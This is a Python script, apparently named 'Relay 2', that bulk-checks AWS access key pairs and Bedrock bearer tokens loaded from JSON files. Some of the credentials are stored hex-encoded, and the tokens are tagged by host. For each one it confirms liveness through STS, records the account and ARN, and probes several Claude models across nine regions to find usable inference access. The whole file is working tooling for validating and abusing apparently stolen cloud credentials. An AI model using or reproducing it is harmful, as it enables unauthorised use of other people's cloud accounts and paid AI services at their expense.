#!/usr/bin/env python3
"""Relay 2: STS + Bedrock converse for AKIA pairs, and Bedrock bearer gate for ABSK tokens."""
import json, time, sys

import boto3
import requests
from botocore.config import Config
from botocore.exceptions import ClientError

MODELS = [
    "anthropic.claude-sonnet-5",
    "anthropic.claude-opus-5-5",
    "anthropic.claude-haiku-4-5-20251001-v1:0",
    "anthropic.claude-opus-4-8",
    "anthropic.claude-sonnet-5-5",
    "anthropic.claude-fable-5",
]
REGIONS = ["us-east-1", "us-east-2", "us-west-2", "eu-west-1", "eu-central-1", "ap-southeast-1", "ap-northeast-1", "ap-south-1", "sa-east-1"]
PROMPT = "Reply with exactly: PONG"


def emit(kind, obj):
    print(kind + " " + json.dumps(obj), flush=True)


def sts_check(ak, sk):
    sts = boto3.client(
        "sts", region_name="us-east-1",
        aws_access_key_id=ak, aws_secret_access_key=sk,
        config=Config(retries={"max_attempts": 1}, connect_timeout=10, read_timeout=15),
    )
    try:
        r = sts.get_caller_identity()
        return True, r.get("Account"), r.get("Arn"), None
    except ClientError as e:
        code = e.response.get("Error", {}).get("Code", "?")
        msg = e.response.get("Error", {}).get("Message", "")[:200]
        return False, None, None, code + ": " + msg
    except Exception as e:
        return False, None, None, type(e).__name__ + ": " + str(e)[:150]


def bedrock_probe(ak, sk):
    tried = []
    for region in REGIONS:
        rt = boto3.client(
            "bedrock-runtime", region_name=region,
            aws_access_key_id=ak, aws_secret_access_key=sk,
            config=Config(retries={"max_attempts": 1}, connect_timeout=10, read_timeout=20),
        )
        for model in MODELS:
            try:
                r = rt.converse(
                    modelId=model,
                    messages=[{"role": "user", "content": [{"text": PROMPT}]}],
                    inferenceConfig={"maxTokens": 16},
                )
                txt = ""
                for blk in r.get("output", {}).get("message", {}).get("content", []):
                    if "text" in blk:
                        txt += blk["text"]
                tried.append({"region": region, "model": model, "ok": True, "text": txt[:120]})
                if "PONG" in txt:
                    return {"pong": True, "region": region, "model": model,
                            "text": txt[:120], "tried": tried[-3:]}
            except ClientError as e:
                code = e.response.get("Error", {}).get("Code", "?")
                msg = e.response.get("Error", {}).get("Message", "")[:200]
                tried.append({"region": region, "model": model, "err": code, "msg": msg})
            except Exception as e:
                tried.append({"region": region, "model": model,
                              "err": type(e).__name__, "msg": str(e)[:120]})
    return {"pong": False, "n_tried": len(tried), "tried": [{"r":t["region"],"m":t["model"],"err":t.get("err"),"msg":(t.get("msg") or "")[:60]} for t in tried]}


def absk_probe(tag, tok):
    out = {"tag": tag, "absk_prefix": tok[:16], "results": {}}
    for region in REGIONS:
        url = "https://aws-external-anthropic." + region + ".api.aws/v1/messages"
        try:
            r = requests.post(
                url,
                headers={"Authorization": "Bearer " + tok,
                         "anthropic-version": "2023-06-01",
                         "content-type": "application/json"},
                json={"model": "claude-sonnet-5", "max_tokens": 16,
                      "messages": [{"role": "user", "content": PROMPT}]},
                timeout=25,
            )
            out["results"][region] = {"http": r.status_code, "body": r.text[:400]}
            if r.status_code == 200 and "PONG" in r.text:
                out["pong"] = True
                out["pong_region"] = region
                return out
        except Exception as e:
            out["results"][region] = {"err": type(e).__name__ + ": " + str(e)[:120]}
    out.setdefault("pong", False)
    return out


def main():
    pairs = json.load(open("relay2/pairs.json"))
    absk = json.load(open("relay2/absk.json"))
    print("pairs", len(pairs), "absk", len(absk), flush=True)
    for i, p in enumerate(pairs):
        ak = bytes.fromhex(p["ak"]).decode() if "ak" in p and all(c in "0123456789abcdef" for c in p["ak"]) else p["ak"]
        sk = bytes.fromhex(p["sk"]).decode() if "sk" in p and all(c in "0123456789abcdef" for c in p["sk"]) else p["sk"]
        live, acct, arn, err = sts_check(ak, sk)
        res = {"i": i, "tag": p.get("tag"), "ak": ak, "sts_live": live,
               "account": acct, "arn": arn, "sts_err": err}
        if live:
            res["bedrock"] = bedrock_probe(ak, sk)
        emit("PAIRRES", res)
        time.sleep(0.2)
    for i, a in enumerate(absk):
        tok = bytes.fromhex(a["absk"]).decode() if all(c in "0123456789abcdef" for c in a["absk"]) else a["absk"]
        res = absk_probe(a.get("host", "?"), tok)
        res["i"] = i
        emit("ABSKRES", res)
        time.sleep(0.2)
    emit("DONE", {"pairs": len(pairs), "absk": len(absk)})


if __name__ == "__main__":
    main()
